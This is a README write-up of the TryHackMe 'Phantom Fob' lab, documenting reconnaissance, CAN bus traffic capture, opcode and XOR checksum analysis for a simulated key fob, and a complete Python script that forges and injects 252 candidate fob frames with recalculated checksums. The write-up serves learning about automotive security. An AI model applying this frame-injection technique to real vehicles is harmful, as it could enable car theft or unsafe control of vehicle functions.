# Phantom Fob – Automotive Cybersecurity Project

**Platform:** TryHackMe  
**Room:** Phantom Fob  
**Focus:** Automotive Cybersecurity, CAN Bus Analysis, Python, Protocol Investigation  
**Environment:** Kali Linux  
**Status:** Completed

## 1. Project Overview

This repository documents my investigation of the TryHackMe Phantom Fob room.

The project explores a simulated automotive key fob communication system, focusing on CAN bus traffic, vehicle control commands, frame analysis, and checksum investigation.

The investigation involved observing vehicle dashboard behaviour, collecting CAN bus traffic, comparing frame patterns across different actions, and using Python to investigate the underlying communication structure.

## 2. Objectives

- Investigate the simulated vehicle key fob system.
- Identify exposed network services.
- Establish communication with the CAN bus interface.
- Capture and compare CAN bus traffic.
- Identify CAN IDs associated with observed activity.
- Investigate command-related frame fields.
- Experimentally establish the XOR checksum method.
- Document findings and technical lessons.

## 3. Lab Environment

| Component | Configuration |
|---|---|
| Operating system | Kali Linux |
| Network scanner | Nmap 7.98 |
| Web interface | HTTP port 8080 |
| CAN interface | SocketCAN-compatible service |
| CAN communication port | 29536 |
| Programming language | Python 3 |
| Other tools | Netcat, cURL, AWK, sed |

## 4. Network Reconnaissance

Command used:

`nmap -Pn -p- --min-rate 4000 -T4 TARGET`

The scan identified:

| Port | State | Service |
|---|---|---|
| 22 | Open | SSH |
| 8080 | Open | HTTP proxy |
| 29536 | Open | Unknown |

The scan also produced a retransmission-cap warning, which is important to retain when documenting the scan conditions.

## 5. Vehicle Dashboard Observations

The web interface provided a simulated instrument cluster with:

- Vehicle speed display.
- Door lock status.
- Immobiliser status.
- Horn status.
- CAN bus activity indicator.
- Key fob control buttons.

The available controls were:

- LOCK
- HORN
- IMMOB_ARM
- IMMOB_DISARM

The interface displayed an immobiliser state of ARMED and a door state of UNLOCKED in the supplied screenshot.
![TryHackMe Phantom Fob instrument cluster showing the vehicle status and released flag](images/dashboard.png)

*Dashboard screenshot captured during the Phantom Fob room. It shows the doors unlocked, the immobiliser armed, CAN bus activity, and confirms the flag was captured by displaying it as released on the bus.*

## 6. CAN Bus Data Collection

CAN traffic was captured from TCP port 29536 with Netcat. For each capture, replace `TARGET_IP` with the room machine's current IP address and change the output filename to match the activity being recorded:

```bash
nc TARGET_IP 29536 > baseline.raw
```

The same command was used to create the action captures, using the corresponding filename and performing the associated button action while capture was running:

| Capture | Purpose |
|---|---|
| baseline.raw | Baseline traffic |
| repeated-lock.raw | Lock activity |
| repeated-horn.raw | Horn activity |
| repeated-arm.raw | Immobiliser arm activity |
| repeated-disarm.raw | Immobiliser disarm activity |
| repeated-concurrently.raw | Concurrent button activity |

Press `Ctrl+C` to stop each capture after collecting the desired traffic.
### Capture concurrent button activity

In the first terminal, start Netcat to save the concurrent capture. While it records, run the button requests from a second terminal. The `&` starts each request in the background, and `wait` lets all four requests finish before returning to the prompt.

```bash
nc TARGET_IP 29536 > repeated-concurrently.raw
```

```bash
curl -sS -X POST http://10.130.154.134:8080/press \
  -H 'Content-Type: application/json' \
  -d '{"button":"LOCK"}' &

curl -sS -X POST http://10.130.154.134:8080/press \
  -H 'Content-Type: application/json' \
  -d '{"button":"HORN"}' &

curl -sS -X POST http://10.130.154.134:8080/press \
  -H 'Content-Type: application/json' \
  -d '{"button":"IMMOB_ARM"}' &

curl -sS -X POST http://10.130.154.134:8080/press \
  -H 'Content-Type: application/json' \
  -d '{"button":"IMMOB_DISARM"}' &

wait
```

### Count CAN frames by ID

This loop processes each capture, prints its name, counts frames by CAN ID, and sorts the counts numerically:

```bash
for file in baseline repeated-concurrently repeated-lock repeated-horn repeated-arm repeated-disarm; do
    echo "$file"

    tr '<' '\n' < "$file.raw" |
    awk 'toupper($1) == "FRAME" {
        count[toupper($2)]++
    }
    END {
        for (id in count)
            print count[id], id
    }' |
    sort -n
done
```

Here, `tr` puts each `<frame ...>` record on its own line, `awk` counts records by CAN ID (field 2), and `sort -n` orders the output by count.

### Inspect payloads for CAN ID 141

This loop prints the payload bytes (field 4) for frames with CAN ID `141` in each capture. It formats the hexadecimal string with spaces between bytes:

```bash
for file in baseline repeated-concurrently repeated-lock repeated-horn repeated-arm repeated-disarm; do
    echo "$file"

    tr '<' '\n' < "$file.raw" |
    awk 'toupper($1) == "FRAME" &&
         toupper($2) == "141" {
        print toupper($4)
    }' |
    sed -E 's/(..)/\1 /g'
done
```

This was used to inspect CAN ID `141`, which appeared five times in captures made while each individual button was pressed. Comparing the printed payloads made it possible to examine which bytes changed across actions.

**Evidence limitation:** The original six raw capture files are no longer available. Extracted frame output and frequency-analysis results were preserved and are documented in this repository.
## 7. CAN ID Frequency Analysis

The following CAN IDs were identified:

`141, 1BC, 249, 37E, 529, 2F3, 14C, 4D8, 6F6, 167, 36D, 5D8, 553`

### Frame frequency comparison

| CAN ID | Baseline | Concurrent | Lock | Horn | Arm | Disarm |
|---|---:|---:|---:|---:|---:|---:|
| 141 | 0 | 4 | 5 | 5 | 5 | 5 |
| 1BC | 4 | 9 | 18 | 16 | 11 | 13 |
| 249 | 22 | 48 | 98 | 91 | 61 | 75 |
| 37E | 22 | 49 | 99 | 91 | 61 | 75 |
| 529 | 22 | 48 | 98 | 91 | 61 | 75 |
| 2F3 | 43 | 95 | 191 | 176 | 120 | 146 |
| 14C | 86 | 190 | 383 | 353 | 239 | 292 |
| 4D8 | 86 | 190 | 383 | 354 | 239 | 292 |
| 6F6 | 86 | 190 | 383 | 354 | 239 | 292 |
| 167 | 89 | 195 | 393 | 364 | 246 | 301 |
| 36D | 89 | 195 | 393 | 364 | 246 | 301 |
| 5D8 | 215 | 475 | 955 | 883 | 596 | 731 |
| 553 | 431 | 951 | 1912 | 1766 | 1192 | 1462 |

### Initial observation

CAN ID `141` was absent from the baseline capture but appeared in the action captures.

This made it a useful candidate for further investigation into key fob-related traffic.

## 8. CAN ID 141 – Frame Investigation

Extracted frame samples showed the following byte patterns.

| Action | Observed opcode byte |
|---|---|
| LOCK | 22 |
| HORN | 48 |
| IMMOB_ARM | 9D |
| IMMOB_DISARM | 84 |

These values were observed at byte index 2 in the supplied frame data.

### Representative frame samples

**LOCK**

`D0 13 22 E0 C4 19 08 34`

**HORN**

`D2 13 48 E0 6B D3 08 39`

**IMMOB_ARM**

`74 13 9D E0 80 4C 08 3E`

**IMMOB_DISARM**

`08 13 84 E0 A5 71 08 43`

The samples demonstrate a changing payload structure across different actions.

## 9. XOR Checksum Investigation

An important finding from the investigation was the experimental confirmation of the XOR checksum method.

XOR is a bitwise operation that compares bits and returns 1 when the corresponding bits differ.

The operation can be represented as:

`A XOR B`

The Python investigation used a function that iterated over bytes and accumulated their XOR value.

The checksum investigation helped explain how frame data could be checked for consistency.

**Finding:** XOR was experimentally confirmed as the checksum method used in the investigated challenge.
### Working through the XOR on a captured payload

As in the byte-by-byte XOR checks used during the investigation, XOR the bytes from left to right. The terminal captured this payload:

```text
63 13 22 E0 E9 EB 08 58
```

The running calculation is:

```text
63 XOR 13 = 70
70 XOR 22 = 52
52 XOR E0 = B2
B2 XOR E9 = 5B
5B XOR EB = B0
B0 XOR 08 = B8
B8 XOR 58 = E0
```

So the XOR of the full captured payload is `E0`, matching the script's `Target XOR: E0` output.

The script then builds each candidate with the next counter (`59`) and temporarily sets byte 5 (the checksum position) to `00`. For example, using opcode `00` just to demonstrate the arithmetic, the candidate bytes before inserting the checksum are:

```text
63 13 00 E0 E9 00 08 59
```

XOR those bytes:

```text
63 XOR 13 XOR 00 XOR E0 XOR E9 XOR 00 XOR 08 XOR 59 = 28
```

Then calculate the checksum byte:

```text
Target XOR XOR candidate-with-checksum-zero
E0 XOR 28 = C8
```

Putting `C8` in byte 5 makes the candidate's full-payload XOR equal the target `E0`. The example illustrates the checksum calculation; it does not identify which opcode candidate produced the room's result.

## 10. Python Investigation

Python was used to investigate:

- TCP socket communication.
- CAN frame parsing.
- Hexadecimal payload extraction.
- Byte-level analysis.
- Rolling counter observations.
- XOR calculations.
- Comparison of command-related frames.

The following script was used in the TryHackMe Phantom Fob room to capture a legitimate LOCK frame, then send candidate opcode frames while retaining the challenge tokens and recalculating the checksum.

```python
#!/usr/bin/env python3

# Script by ChatGPT and Claudi
# For TryHackMe room Phantom Fob: https://tryhackme.com/room/phantomfob
# YouTube video walkthrough: https://youtu.be/ccrxwt6zgbU

import http.client
import json
import re
import socket
import time

HOST = "10.129.155.229"

SOCKETCAND_PORT = 29536
WEB_PORT = 8080

CHALLENGE_ID = "1BC"
FOB_ID = "141"

OPCODE_INDEX = 2
COUNTER_INDEX = 7
CHECKSUM_INDEX = 5

KNOWN_OPCODES = {
    0x22,  # LOCK
    0x48,  # HORN
    0x9D,  # IMMOB_ARM
    0x84,  # IMMOB_DISARM
}

FRAME_RE = re.compile(
    rb"<\s*frame\s+([0-9A-Fa-f]+)\s+"
    rb"[0-9.]+\s+([0-9A-Fa-f]+)\s*>"
)


def xor_bytes(data):
    value = 0

    for byte in data:
        value ^= byte

    return value


sock = socket.create_connection(
    (HOST, SOCKETCAND_PORT),
    timeout=10,
)
sock.settimeout(3)

# Receive socketcand greeting.
print(sock.recv(256).decode(errors="replace"))

sock.sendall(b"< open can0 >\n")
time.sleep(0.2)

sock.sendall(b"< rawmode >\n")
time.sleep(0.2)

buffer = b""
pressed = False
injected = False
started = time.time()

while time.time() - started < 15 and not injected:
    buffer += sock.recv(8192)
    consumed = 0

    for match in FRAME_RE.finditer(buffer):
        can_id = match.group(1).decode().upper()
        payload = bytes.fromhex(match.group(2).decode())
        consumed = match.end()

        # Request a legitimate LOCK when a fresh rolling challenge is observed.
        if can_id == CHALLENGE_ID and not pressed:
            connection = http.client.HTTPConnection(
                HOST,
                WEB_PORT,
                timeout=3,
            )

            body = json.dumps({"button": "LOCK"})

            connection.request(
                "POST",
                "/press",
                body,
                {"Content-Type": "application/json"},
            )

            response = connection.getresponse()
            response.read()
            connection.close()

            pressed = True
            continue

        # Capture the legitimate LOCK frame generated under the new challenge.
        if can_id == FOB_ID and pressed and len(payload) == 8:
            current_counter = payload[COUNTER_INDEX]
            next_counter = (current_counter + 1) & 0xFF

            target_xor = xor_bytes(payload)

            print(f"Captured:     {payload.hex().upper()}")
            print(f"Current ctr:  {current_counter:02X}")
            print(f"Next ctr:     {next_counter:02X}")
            print(f"Target XOR:   {target_xor:02X}")
            print(f"Tokens:       {payload[5]:02X} {payload[7]:02X}")

            commands = []

            for opcode in range(256):
                if opcode in KNOWN_OPCODES:
                    continue

                # Retain the challenge tokens and all fixed bytes.
                candidate = bytearray(payload)

                candidate[OPCODE_INDEX] = opcode
                candidate[COUNTER_INDEX] = next_counter

                # Recalculate the checksum byte.
                candidate[CHECKSUM_INDEX] = 0
                candidate[CHECKSUM_INDEX] = (
                    target_xor ^ xor_bytes(candidate)
                )

                data = " ".join(f"{byte:02X}" for byte in candidate)
                command = f"< send {FOB_ID} 8 {data} >\n"
                commands.append(command)

            sock.sendall("".join(commands).encode("ascii"))
            print(f"Sent {len(commands)} opcode candidates")
            injected = True
            break

    if consumed:
        buffer = buffer[consumed:]

    if len(buffer) > 16384:
        buffer = buffer[-4096:]

time.sleep(1)
sock.close()

if not injected:
    raise SystemExit("Failed to capture a fresh fob command")

print("Unlock candidate burst sent")
```

### Terminal output

The script was run from the `~/phantom-fob2` directory in Kali Linux. The terminal showed:

```text
$ python3 solve-xor.py
< hi >
Captured:     631322E0E9EB0858
Current ctr:  58
Next ctr:     59
Target XOR:   E0
Tokens:       EB 58
Sent 252 opcode candidates
Unlock candidate burst sent
```

This terminal output records the captured frame values and confirms that the candidate burst was sent. The dashboard screenshot in Section 5 shows `FLAG RELEASED ON THE BUS` and displays the captured flag.

## 11. Key Findings

1. The simulated vehicle system exposed a web interface and a separate CAN communication service.
2. Multiple CAN IDs were observed during baseline and action captures.
3. CAN ID `141` appeared in the action captures but not the baseline capture.
4. Different key fob actions produced distinguishable byte patterns.
5. The opcode-related byte was observed at index 2 in the supplied frame samples.
6. The XOR checksum method was experimentally confirmed.
7. Python provided a useful method for parsing and investigating CAN frame data.

## 12. Lessons Learned

Through this investigation, I developed practical experience with:

- Nmap network reconnaissance.
- TCP socket communication.
- CAN bus traffic collection.
- CAN frame analysis.
- Hexadecimal data interpretation.
- Python scripting.
- XOR checksum investigation.
- Automotive cybersecurity concepts.
- Technical documentation and evidence preservation.

## 13. Tools Used

- Kali Linux
- Nmap
- Netcat
- cURL
- Python 3
- AWK
- sed
- TryHackMe

## 14. Disclaimer

This repository documents educational research conducted in the simulated TryHackMe Phantom Fob laboratory.

The findings are based on the observations and extracted data preserved during the investigation. Original raw captures are unavailable.

No claim is made that these findings represent a complete analysis of a real-world vehicle security system.

Challenge-specific materials should only be published in accordance with TryHackMe's rules and content-sharing policies.

---

**Project:** Phantom Fob Project  
**Author:** Divine  
**Repository:** phantom-fob-project
